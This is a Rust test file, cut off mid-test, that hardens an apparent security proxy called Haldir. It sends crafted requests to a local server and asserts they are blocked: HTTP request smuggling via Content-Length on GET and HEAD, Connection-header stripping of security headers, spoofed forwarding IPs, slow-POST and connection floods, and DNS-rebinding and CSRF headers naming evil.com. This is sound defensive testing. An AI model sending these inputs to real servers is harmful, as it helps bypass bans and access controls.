use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use axum::Router;
use axum::body::Body;
use axum::http::header::CONNECTION;
use axum::http::{HeaderMap, Request, StatusCode, Uri};
use axum::routing::any;
use haldir_core::{
    ActorKey, CanaryEngine, CanaryId, CanaryKind, DEFAULT_HTTP_API_KEY_SCOPE,
    DEFAULT_HTTP_BEARER_SCOPE, DEFAULT_HTTP_ROUTE_SCOPE, DeploymentMode, EnforcementAction,
    EnforcementCommand, HaldirConfig, KeyRing,
};
use haldir_enforce::{BanTable, HEADER_SIGNATURE_256, compute_hmac_sha256_header};
use haldir_http::{HaldirHttpServer, HttpDeps, HttpError, HttpServerConfig, PeerInfo};
use ipnet::IpNet;
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::watch;
use tower::ServiceExt;

const NODE_SECRET: [u8; 32] = [0x33; 32];
const CANARY_SECRET: [u8; 32] = [0x9C; 32];
const INGEST_SECRET: &[u8] = b"haldir-redteam-hardening-secret-key";

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .expect("clock after epoch")
        .as_millis() as u64
}

fn fresh_engine() -> CanaryEngine {
    CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new())
}

fn base_policy(mode: DeploymentMode, allowlist: Vec<IpNet>, trusted: Vec<IpNet>) -> HaldirConfig {
    let mut cfg = HaldirConfig {
        mode,
        shadow_mode: false,
        allowlist_cidrs: allowlist,
        inline_decision_timeout_ms: 50,
        trusted_proxies: trusted,
        ..HaldirConfig::default()
    };
    cfg.http.listen_addr = "127.0.0.1:0".to_owned();
    cfg.http.admin_listen_addr = "127.0.0.1:0".to_owned();
    cfg.http.allowed_origin = "http://127.0.0.1".to_owned();
    cfg.http.inline_proxy_permits = 32;
    cfg.http.tarpit_permits = 16;
    cfg.http.inject_web_canaries = false;
    cfg.llm.enabled = false;
    cfg
}

fn make_deps(
    allowlist: Vec<IpNet>,
    engine: CanaryEngine,
    ingest_secret: Option<Vec<u8>>,
) -> (HttpDeps, Arc<BanTable>) {
    let ban_table = Arc::new(BanTable::new(allowlist));
    let deps = HttpDeps {
        ban_table: Arc::clone(&ban_table),
        canary_engine: Arc::new(engine),
        store: None,
        llm: None,
        ingest_secret,
        node_secret: NODE_SECRET,
        metrics_renderer: Some(Arc::new(|| "# HELP redteam_ok 1\nredteam_ok 1\n".to_owned())),
    };
    (deps, ban_table)
}

async fn spawn_echo_upstream() -> (SocketAddr, Arc<AtomicUsize>, watch::Sender<bool>) {
    let hits = Arc::new(AtomicUsize::new(0));
    let app = Router::new().fallback(any({
        let hits = Arc::clone(&hits);
        move |uri: Uri, headers: HeaderMap| {
            let hits = Arc::clone(&hits);
            async move {
                hits.fetch_add(1, Ordering::SeqCst);
                let mut hdr_map = serde_json::Map::new();
                for (name, val) in &headers {
                    if let Ok(v) = val.to_str() {
                        hdr_map.insert(name.as_str().to_owned(), Value::String(v.to_owned()));
                    }
                }
                (
                    StatusCode::OK,
                    axum::Json(json!({
                        "path": uri.path(),
                        "headers": hdr_map,
                    })),
                )
            }
        }
    }));
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind upstream");
    let addr = listener.local_addr().expect("upstream addr");
    let (tx, mut rx) = watch::channel(false);
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async move {
                let _ = rx.changed().await;
            })
            .await;
    });
    (addr, hits, tx)
}

async fn send_raw_http(addr: SocketAddr, raw: &[u8]) -> String {
    let mut stream = TcpStream::connect(addr).await.expect("tcp connect");
    stream.write_all(raw).await.expect("write raw request");
    let mut buf = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(2), stream.read_to_end(&mut buf))
        .await
        .expect("read response");
    String::from_utf8_lossy(&buf).into_owned()
}

fn header_ci_contains(raw_http: &str, name: &str, needle: &str) -> bool {
    let head = raw_http.split("\r\n\r\n").next().unwrap_or(raw_http);
    head.lines().any(|line| {
        line.split_once(':').is_some_and(|(k, v)| {
            k.trim().eq_ignore_ascii_case(name)
                && v.to_ascii_lowercase().contains(&needle.to_ascii_lowercase())
        })
    })
}

fn parse_raw_http_json_body(raw_http: &str) -> Value {
    let (_, body) = raw_http.split_once("\r\n\r\n").expect("HTTP header/body split");
    let trimmed = body.trim();
    if let Ok(v) = serde_json::from_str::<Value>(trimmed) {
        return v;
    }
    // Handle chunked transfer encoding if hyper chunked the upstream response.
    let mut decoded = String::new();
    let mut lines = trimmed.lines();
    while let Some(size_line) = lines.next() {
        let Ok(len) = usize::from_str_radix(size_line.trim(), 16) else {
            break;
        };
        if len == 0 {
            break;
        }
        if let Some(chunk) = lines.next() {
            decoded.push_str(chunk);
        }
    }
    serde_json::from_str(&decoded).expect("parse chunked JSON body")
}

/// Where this node has the page that asks what a picture shows, and the names of its two fields.
fn check_page() -> (String, [&'static str; 2]) {
    let company = haldir_core::Company::of(&NODE_SECRET);
    (haldir_core::decoys::check_path(&company), haldir_core::decoys::check_fields(&company))
}

/// The token in the form of that page.
fn check_token(page: &str) -> String {
    let marker = format!("name=\"{}\" value=\"", check_page().1[0]);
    page.split(&marker).nth(1).and_then(|rest| rest.split('"').next()).unwrap_or_else(|| panic!("no token in {page}")).to_owned()
}

#[tokio::test]
async fn test_inline_get_head_content_length_smuggling_and_dynamic_connection_stripping() {
    let (upstream_addr, hits, up_tx) = spawn_echo_upstream().await;
    let mut policy = base_policy(
        DeploymentMode::Inline,
        Vec::new(),
        vec!["127.0.0.1/8".parse().expect("cidr")],
    );
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    let (deps, _) = make_deps(Vec::new(), fresh_engine(), None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let proxy_addr = server.local_addr();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // 1. GET with Content-Length: 20 must be rejected with 400 + Connection: close, 0 upstream hits.
    let smuggle_get = send_raw_http(
        proxy_addr,
        b"GET /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 20\r\nConnection: keep-alive\r\n\r\nGET /evil HTTP/1.1\r\n",
    )
    .await;
    assert!(
        smuggle_get.starts_with("HTTP/1.1 400 Bad Request"),
        "expected 400 on GET with CL:20, got: {smuggle_get}"
    );
    assert!(header_ci_contains(&smuggle_get, "connection", "close"));
    assert_eq!(hits.load(Ordering::SeqCst), 0);

    // 2. HEAD with Content-Length: 5 must also be rejected with 400 + Connection: close.
    let smuggle_head = send_raw_http(
        proxy_addr,
        b"HEAD /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 5\r\n\r\nhello",
    )
    .await;
    assert!(
        smuggle_head.starts_with("HTTP/1.1 400 Bad Request"),
        "expected 400 on HEAD with CL:5, got: {smuggle_head}"
    );
    assert!(header_ci_contains(&smuggle_head, "connection", "close"));
    assert_eq!(hits.load(Ordering::SeqCst), 0);

    // 3. GET with Content-Length: 0 + dynamic Connection-nominated header + Proxy-Connection:
    // strips Content-Length, Proxy-Connection, and X-Hop-Custom before writing authoritative XFF/X-Real-IP.
    let clean = send_raw_http(
        proxy_addr,
        b"GET /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 203.0.113.15\r\nContent-Length: 0\r\nProxy-Connection: keep-alive\r\nConnection: X-Hop-Custom, close\r\nX-Hop-Custom: secret-hop\r\n\r\n",
    )
    .await;
    assert!(clean.starts_with("HTTP/1.1 200 OK"), "got: {clean}");
    let json = parse_raw_http_json_body(&clean);
    let hdrs = json["headers"].as_object().expect("headers object");
    assert!(!hdrs.contains_key("content-length"), "CL:0 leaked: {hdrs:?}");
    assert!(!hdrs.contains_key("proxy-connection"), "Proxy-Connection leaked: {hdrs:?}");
    assert!(!hdrs.contains_key("x-hop-custom"), "dynamic Connection header leaked: {hdrs:?}");
    assert_eq!(hdrs.get("x-forwarded-for").and_then(Value::as_str), Some("203.0.113.15"));
    assert_eq!(hdrs.get("x-real-ip").and_then(Value::as_str), Some("203.0.113.15"));
    assert_eq!(hits.load(Ordering::SeqCst), 1);

    let _ = shut_tx.send(true);
    let _ = up_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_hop_by_hop_connection_abuse_x_haldir_client_ip_and_stripped_ip_fail_closed() {
    let (upstream_addr, hits, up_tx) = spawn_echo_upstream().await;
    let allowlist: Vec<IpNet> = vec!["127.0.0.1/8".parse().expect("allowlist")];
    let trusted: Vec<IpNet> = vec!["127.0.0.1/8".parse().expect("trusted")];

    let mut inline_policy = base_policy(DeploymentMode::Inline, allowlist.clone(), trusted.clone());
    inline_policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    inline_policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    let (inline_deps, inline_bans) = make_deps(allowlist.clone(), fresh_engine(), None);
    let inline_srv = HaldirHttpServer::bind(HttpServerConfig::new(inline_policy), inline_deps)
        .expect("bind inline");
    let inline_addr = inline_srv.local_addr();
    let check_addr = inline_srv.check_addr().expect("check_addr");
    let (inline_shut, inline_rx) = watch::channel(false);
    let inline_task = tokio::spawn(inline_srv.serve(inline_rx));

    let standalone_policy = base_policy(DeploymentMode::Standalone, allowlist.clone(), trusted);
    let (standalone_deps, _) = make_deps(allowlist, fresh_engine(), None);
    let standalone_srv =
        HaldirHttpServer::bind(HttpServerConfig::new(standalone_policy), standalone_deps)
            .expect("bind standalone");
    let standalone_addr = standalone_srv.local_addr();
    let (stand_shut, stand_rx) = watch::channel(false);
    let stand_task = tokio::spawn(standalone_srv.serve(stand_rx));

    // 1. Malicious Connection: <security-header> rejected with 400 + Connection: close everywhere.
    for victim_hdr in [
        "X-Forwarded-For",
        "X-Real-IP",
        "X-Haldir-Client-IP",
        "X-Original-URI",
        "X-Forwarded-Uri",
        "Authorization",
        "Cookie",
        "X-Api-Key",
        "X-JA4",
    ] {
        for (label, addr, path) in [
            ("check", check_addr, "/_haldir/check"),
            ("inline", inline_addr, "/api/data"),
            ("standalone", standalone_addr, "/"),
        ] {
            let raw = format!(
                "GET {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.5\r\nConnection: keep-alive, {victim_hdr}\r\n\r\n"
            );
            let resp = send_raw_http(addr, raw.as_bytes()).await;
            assert!(
                resp.starts_with("HTTP/1.1 400 Bad Request"),
                "{label} failed to reject Connection: {victim_hdr}: {resp}"
            );
            assert!(
                header_ci_contains(&resp, "connection", "close"),
                "{label} missing Connection: close for {victim_hdr}: {resp}"
            );
        }
    }
    assert_eq!(hits.load(Ordering::SeqCst), 0);

    // 2. X-Haldir-Client-IP takes highest priority over X-Forwarded-For and X-Real-IP.
    let banned_ip: IpAddr = "198.51.100.61".parse().expect("ip");
    inline_bans.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp { ip: banned_ip, ttl_secs: 600 },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let client = reqwest::Client::new();
    let hcip_resp = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Haldir-Client-IP", "198.51.100.61")
        .header("X-Forwarded-For", "127.0.0.9")
        .header("X-Real-IP", "127.0.0.9")
        .header("X-Original-URI", "/api/items")
        .send()
        .await
        .expect("x-haldir-client-ip check");
    assert_eq!(hcip_resp.status(), StatusCode::FORBIDDEN);

    // 3. Trusted proxy with X-Original-URI (or Envoy suffix) but stripped IP headers -> 400 (NOT allowlisted 127.0.0.1!).
    for (url, extra_hdr) in [
        (format!("http://{check_addr}/_haldir/check"), Some(("X-Original-URI", "/admin"))),
        (format!("http://{check_addr}/_haldir/check"), Some(("X-Forwarded-Uri", "/admin"))),
        (format!("http://{check_addr}/_haldir/check/admin"), None),
    ] {
        let mut req = client.get(url);
        if let Some((k, v)) = extra_hdr {
            req = req.header(k, v);
        }
        let resp = req.send().await.expect("stripped ip check");
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
        assert!(resp.text().await.expect("body").contains("missing or invalid client ip"));
    }

    // 4. Direct loopback health/manual probe to /_haldir/check with NO proxied markers still returns 200 allow.
    let direct_ok = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .send()
        .await
        .expect("direct loopback check");
    assert_eq!(direct_ok.status(), StatusCode::OK);
    assert_eq!(
        direct_ok.headers().get("x-haldir-decision").and_then(|v| v.to_str().ok()),
        Some("allow")
    );

    let _ = inline_shut.send(true);
    let _ = stand_shut.send(true);
    let _ = up_tx.send(true);
    inline_task.await.expect("join inline").expect("serve inline");
    stand_task.await.expect("join standalone").expect("serve standalone");
}

#[tokio::test]
async fn test_multi_xff_non_utf8_no_x_real_ip_fallback_and_envoy_suffix_precedence() {
    let (upstream_addr, _, up_tx) = spawn_echo_upstream().await;
    let allowlist: Vec<IpNet> = vec!["10.99.0.0/16".parse().expect("allowlist")];
    let trusted: Vec<IpNet> = vec!["127.0.0.1/8".parse().expect("trusted")];

    let engine = fresh_engine();
    let route_canary = engine.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xE1; 8]),
        DEFAULT_HTTP_ROUTE_SCOPE,
    );

    let mut policy = base_policy(DeploymentMode::Inline, allowlist.clone(), trusted);
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    let (deps, ban_table) = make_deps(allowlist, engine, None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let proxy_addr = server.local_addr();
    let check_addr = server.check_addr().expect("check_addr");
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    let banned_ip: IpAddr = "198.51.100.77".parse().expect("ip");
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp { ip: banned_ip, ttl_secs: 600 },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let tarpit_ip: IpAddr = "198.51.100.78".parse().expect("ip");
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::TarpitIp { actor: ActorKey::Ip(tarpit_ip), ttl_secs: 600 },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );

    // 1. HAProxy-style multiple X-Forwarded-For headers: spoofed first (allowlisted), real second (banned) -> 403!
    let multi_xff = send_raw_http(
        check_addr,
        b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 10.99.0.1\r\nX-Forwarded-For: 198.51.100.77\r\nX-Original-URI: /api\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(multi_xff.starts_with("HTTP/1.1 403 Forbidden"), "got: {multi_xff}");

    // 2. Non-UTF-8 first X-Forwarded-For + real second X-Forwarded-For -> resolves real second -> 403!
    let mut bad_first_xff = b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: ".to_vec();
    bad_first_xff.extend_from_slice(&[0xFF, 0xFE]);
    bad_first_xff.extend_from_slice(
        b"\r\nX-Forwarded-For: 198.51.100.77\r\nX-Real-IP: 10.99.0.1\r\nX-Original-URI: /api\r\nConnection: close\r\n\r\n",
    );
    let bad_first_resp = send_raw_http(check_addr, &bad_first_xff).await;
    assert!(bad_first_resp.starts_with("HTTP/1.1 403 Forbidden"), "got: {bad_first_resp}");

    // 3. Single non-UTF-8 X-Forwarded-For + allowlisted X-Real-IP MUST NOT fall back to X-Real-IP!
    let mut bad_only_xff = b"GET /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: ".to_vec();
    bad_only_xff.extend_from_slice(&[0xFF, 0xFE]);
    bad_only_xff.extend_from_slice(b"\r\nX-Real-IP: 10.99.0.1\r\nConnection: close\r\n\r\n");
    let bad_only_resp = send_raw_http(proxy_addr, &bad_only_xff).await;
    assert!(bad_only_resp.starts_with("HTTP/1.1 200 OK"), "got: {bad_only_resp}");
    let body_json = parse_raw_http_json_body(&bad_only_resp);
    assert_eq!(
        body_json["headers"]["x-forwarded-for"].as_str(),
        Some("127.0.0.1"),
        "non-UTF-8 XFF must fall back to effective_peer, never X-Real-IP: {body_json}"
    );

    // 4. Multiple X-Real-IP headers (no XFF): last occurrence wins -> 403!
    let multi_xrip = send_raw_http(
        check_addr,
        b"GET /_haldir/check HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Real-IP: 10.99.0.1\r\nX-Real-IP: 198.51.100.77\r\nX-Original-URI: /api\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(multi_xrip.starts_with("HTTP/1.1 403 Forbidden"), "got: {multi_xrip}");

    // 5. Envoy suffix_uri takes strict precedence over spoofed X-Forwarded-Uri: /!
    let client = reqwest::Client::new();
    let envoy_resp = client
        .get(format!("http://{check_addr}/_haldir/check/admin/{route_canary}"))
        .header("X-Forwarded-For", "203.0.113.41")
        .header("X-Forwarded-Uri", "/")
        .send()
        .await
        .expect("envoy suffix precedence");
    assert_eq!(envoy_resp.status(), StatusCode::FORBIDDEN);
    assert_eq!(envoy_resp.headers().get("x-haldir-decision").expect("hdr"), "block");

    // 6. Nginx X-Original-URI takes precedence over spoofed X-Forwarded-Uri: /!
    let nginx_resp = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "203.0.113.42")
        .header("X-Original-URI", format!("/admin/{route_canary}"))
        .header("X-Forwarded-Uri", "/")
        .send()
        .await
        .expect("nginx x-original-uri precedence");
    assert_eq!(nginx_resp.status(), StatusCode::FORBIDDEN);
    assert_eq!(nginx_resp.headers().get("x-haldir-decision").expect("hdr"), "block");

    // 7. Envoy client query ?tarpit_status=418 cannot toggle 418 when suffix_uri is present!
    let envoy_418 = client
        .get(format!("http://{check_addr}/_haldir/check/items?tarpit_status=418"))
        .header("X-Forwarded-For", "198.51.100.78")
        .send()
        .await
        .expect("envoy query tarpit_status");
    assert_eq!(envoy_418.status(), StatusCode::FORBIDDEN);
    assert_eq!(envoy_418.headers().get("x-haldir-decision").expect("hdr"), "tarpit");

    let _ = shut_tx.send(true);
    let _ = up_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_per_ip_connection_cap_early_drop_and_slow_post_body_timeout() {
    // Part A: Dual-stack listener with max_connections_per_ip = 3 and NO trusted proxies.
    let mut policy = base_policy(DeploymentMode::Standalone, Vec::new(), Vec::new());
    policy.http.listen_addr = "[::]:0".to_owned();
    policy.http.max_connections_per_ip = 3;
    let mut cfg = HttpServerConfig::new(policy);
    cfg.header_read_timeout = Duration::from_secs(10);
    cfg.body_read_timeout = Duration::from_millis(200);
    cfg.tarpit_chunk_delay = Duration::ZERO;
    cfg.tarpit_max_chunks = 4;

    let (deps, ban_table) = make_deps(Vec::new(), fresh_engine(), None);
    let server = HaldirHttpServer::bind(cfg, deps).expect("bind dual-stack standalone");
    let port = server.local_addr().port();
    let v4_addr = SocketAddr::from(([127, 0, 0, 1], port));
    let v6_addr = SocketAddr::from(([0, 0, 0, 0, 0, 0, 0, 1], port));
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // Hold 3 incomplete TCP sockets from IP #1 (127.0.0.1).
    let mut held = Vec::new();
    for _ in 0..3 {
        let mut s = TcpStream::connect(v4_addr).await.expect("hold connect");
        s.write_all(b"GET / HTTP/1.1\r\n").await.expect("partial write");
        held.push(s);
    }
    tokio::time::sleep(Duration::from_millis(50)).await;

    // 4th socket from IP #1 (127.0.0.1) MUST be shed immediately at accept().
    let mut shed = TcpStream::connect(v4_addr).await.expect("4th connect");
    let _ = shed
        .write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await;
    let mut shed_buf = [0u8; 64];
    let shed_res = tokio::time::timeout(Duration::from_secs(2), shed.read(&mut shed_buf))
        .await
        .expect("shed read timeout");
    assert!(matches!(shed_res, Ok(0) | Err(_)), "4th socket should be shed: {shed_res:?}");

    // IP #2 ([::1]) is NOT starved by IP #1 and gets 200 OK immediately!
    let second_ip_resp = send_raw_http(
        v6_addr,
        b"GET / HTTP/1.1\r\nHost: [::1]\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(
        second_ip_resp.starts_with("HTTP/1.1 200 OK"),
        "second IP starved by first IP cap: {second_ip_resp}"
    );

    // Release IP #1 sockets -> IP #1 recovers cleanly.
    drop(held);
    tokio::time::sleep(Duration::from_millis(60)).await;
    let recovered = send_raw_http(
        v4_addr,
        b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(recovered.starts_with("HTTP/1.1 200 OK"), "got: {recovered}");

    // Part B: Slow-POST stalled body times out cleanly with 408 + Connection: close on the check page & /mcp.
    for path in [check_page().0.as_str(), "/mcp"] {
        let mut slow_post = TcpStream::connect(v4_addr).await.expect("slow post connect");
        let req = format!(
            "POST {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: 100\r\n\r\n{{\"partial\":"
        );
        slow_post.write_all(req.as_bytes()).await.expect("write partial body");
        let mut resp_buf = Vec::new();
        let _ = tokio::time::timeout(Duration::from_secs(2), slow_post.read_to_end(&mut resp_buf))
            .await
            .expect("slow post must time out within 2s");
        let resp = String::from_utf8_lossy(&resp_buf);
        assert!(
            resp.starts_with("HTTP/1.1 408 Request Timeout"),
            "expected 408 on slow POST {path}, got: {resp}"
        );
        assert!(header_ci_contains(&resp, "connection", "close"));
    }

    // Oversized body (> 16 KiB) on POST the check page immediately returns 413 Payload Too Large.
    let oversize = send_raw_http(
        v4_addr,
        format!("POST {} HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: 32768\r\nConnection: close\r\n\r\n", check_page().0).as_bytes(),
    )
    .await;
    assert!(
        oversize.starts_with("HTTP/1.1 413 Payload Too Large"),
        "expected 413 on oversize verify POST, got: {oversize}"
    );

    // Part C: BanVerdict::Drop early TCP drop at accept() vs BanVerdict::Tarpit still reachable!
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp {
                ip: IpAddr::V4(Ipv4Addr::LOCALHOST),
                ttl_secs: 600,
            },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let mut dropped = TcpStream::connect(v4_addr).await.expect("dropped connect");
    let _ = dropped
        .write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await;
    let mut drop_buf = [0u8; 64];
    let drop_res = tokio::time::timeout(Duration::from_secs(2), dropped.read(&mut drop_buf))
        .await
        .expect("early drop must close immediately");
    assert!(
        matches!(drop_res, Ok(0) | Err(_)),
        "DropIp must shed at accept() without HTTP reply: {drop_res:?}"
    );

    // Unban and apply TarpitIp -> InvTarpitReachable must still serve 200 OK tarpit!
    ban_table.unban_ip(IpAddr::V4(Ipv4Addr::LOCALHOST));
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::TarpitIp {
                actor: ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)),
                ttl_secs: 600,
            },
            None,
            2,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let tarpit_resp = send_raw_http(
        v4_addr,
        b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(tarpit_resp.starts_with("HTTP/1.1 200 OK"), "tarpit must stay reachable: {tarpit_resp}");

    let _ = shut_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_admin_dns_rebinding_csrf_content_type_replay_timestamp_and_check_host_compat() {
    let policy = base_policy(
        DeploymentMode::ForwardAuth,
        Vec::new(),
        vec!["127.0.0.1/8".parse().expect("cidr")],
    );
    let (deps, _) = make_deps(Vec::new(), fresh_engine(), Some(INGEST_SECRET.to_vec()));
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let admin_addr = server.admin_addr();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // 1. DNS rebinding Host: evil.com:9090 -> 421 Misdirected Request across control-plane routes.
    for path in ["/metrics", "/_haldir/admin/bans", "/_haldir/admin/bait-snippet"] {
        let req = format!("GET {path} HTTP/1.1\r\nHost: evil.com:9090\r\nConnection: close\r\n\r\n");
        let resp = send_raw_http(admin_addr, req.as_bytes()).await;
        assert!(
            resp.starts_with("HTTP/1.1 421 Misdirected Request"),
            "expected 421 for Host: evil.com on {path}, got: {resp}"
        );
    }

    // 2. Host: 127.0.0.1:<port> and Host: localhost:<port> are allowed (200 OK).
    for host in [format!("127.0.0.1:{}", admin_addr.port()), format!("localhost:{}", admin_addr.port())] {
        let req = format!("GET /_haldir/admin/bans HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n");
        let resp = send_raw_http(admin_addr, req.as_bytes()).await;
        assert!(resp.starts_with("HTTP/1.1 200 OK"), "expected 200 for Host: {host}, got: {resp}");
    }

    // 3. Cross-origin Origin and Sec-Fetch-Site: cross-site -> 403 Forbidden.
    let client = reqwest::Client::new();
    let origin_resp = client
        .get(format!("http://{admin_addr}/_haldir/admin/bans"))
        .header("Origin", "https://evil.com")
        .send()
        .await
        .expect("origin csrf");
    assert_eq!(origin_resp.status(), StatusCode::FORBIDDEN);

    let sfs_resp = client
        .get(format!("http://{admin_addr}/metrics"))
        .header("Sec-Fetch-Site", "cross-site")
        .send()
        .await
        .expect("sec-fetch-site csrf");
    assert_eq!(sfs_resp.status(), StatusCode::FORBIDDEN);

    let sfs_none = client
        .get(format!("http://{admin_addr}/metrics"))
        .header("Sec-Fetch-Site", "none")
        .send()
        .await
        .expect("sec-fetch-site none");
    assert_eq!(sfs_none.status(), StatusCode::OK);

    // 4. POST /_haldir/admin/unban rejects text/plain with 415 Unsupported Media Type.
    let unban_body = serde_json::to_vec(&json!({ "ip": "198.51.100.12" })).expect("json");
    let valid_sig = compute_hmac_sha256_header(INGEST_SECRET, &unban_body).expect("hmac");
    let text_plain = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "text/plain")
        .header(HEADER_SIGNATURE_256, &valid_sig)
        .body(unban_body.clone())
        .send()
        .await
        .expect("unban text/plain");
    assert_eq!(text_plain.status(), StatusCode::UNSUPPORTED_MEDIA_TYPE);

    // 5. Optional X-Haldir-Timestamp replay check: stale -> 401, unbound body MAC + ts -> 401, v2 bound -> 200.
    let stale_ts = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json; charset=utf-8")
        .header(HEADER_SIGNATURE_256, &valid_sig)
        .header("X-Haldir-Timestamp", "1000")
        .body(unban_body.clone())
        .send()
        .await
        .expect("stale ts");
    assert_eq!(stale_ts.status(), StatusCode::UNAUTHORIZED);

    let ts_now = (now_ms() / 1_000).to_string();
    let unbound_ts = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json; charset=utf-8")
        .header(HEADER_SIGNATURE_256, &valid_sig)
        .header("X-Haldir-Timestamp", &ts_now)
        .body(unban_body.clone())
        .send()
        .await
        .expect("unbound ts");
    assert_eq!(unbound_ts.status(), StatusCode::UNAUTHORIZED);

    let v2_sig = compute_v2_hmac_header(
        INGEST_SECRET,
        &ts_now,
        "POST",
        "/_haldir/admin/unban",
        &unban_body,
    );
    let fresh_ts = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json; charset=utf-8")
        .header(HEADER_SIGNATURE_256, &v2_sig)
        .header("X-Haldir-Timestamp", &ts_now)
        .body(unban_body)
        .send()
        .await
        .expect("fresh ts");
    assert_eq!(fresh_ts.status(), StatusCode::OK);

    // 6. Combined admin router STILL allows /_haldir/check with client Host: app.example.com!
    let check_host = send_raw_http(
        admin_addr,
        b"GET /_haldir/check HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 203.0.113.5\r\nX-Forwarded-Uri: /home\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(
        check_host.starts_with("HTTP/1.1 200 OK"),
        "admin_security_guard must not block /_haldir/check: {check_host}"
    );

    let _ = shut_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_keep_alive_post_ban_closure_and_tarpit_immediate_body_cap() {
    let (upstream_addr, hits, up_tx) = spawn_echo_upstream().await;
    let mut policy = base_policy(
        DeploymentMode::Inline,
        Vec::new(),
        vec!["127.0.0.1/8".parse().expect("cidr")],
    );
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.tarpit_max_body_bytes = 256;

    let (deps, ban_table) = make_deps(Vec::new(), fresh_engine(), None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let proxy_addr = server.local_addr();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));

    // 1. Open keep-alive TCP socket BEFORE ban and send Request 1 -> 200 OK.
    let mut ka = TcpStream::connect(proxy_addr).await.expect("ka connect");
    ka.write_all(
        b"GET /api/ok HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.88\r\nConnection: keep-alive\r\n\r\n",
    )
    .await
    .expect("write req 1");
    let mut buf1 = vec![0u8; 4096];
    let n1 = tokio::time::timeout(Duration::from_secs(2), ka.read(&mut buf1))
        .await
        .expect("read req 1")
        .expect("read ok");
    let resp1 = String::from_utf8_lossy(&buf1[..n1]);
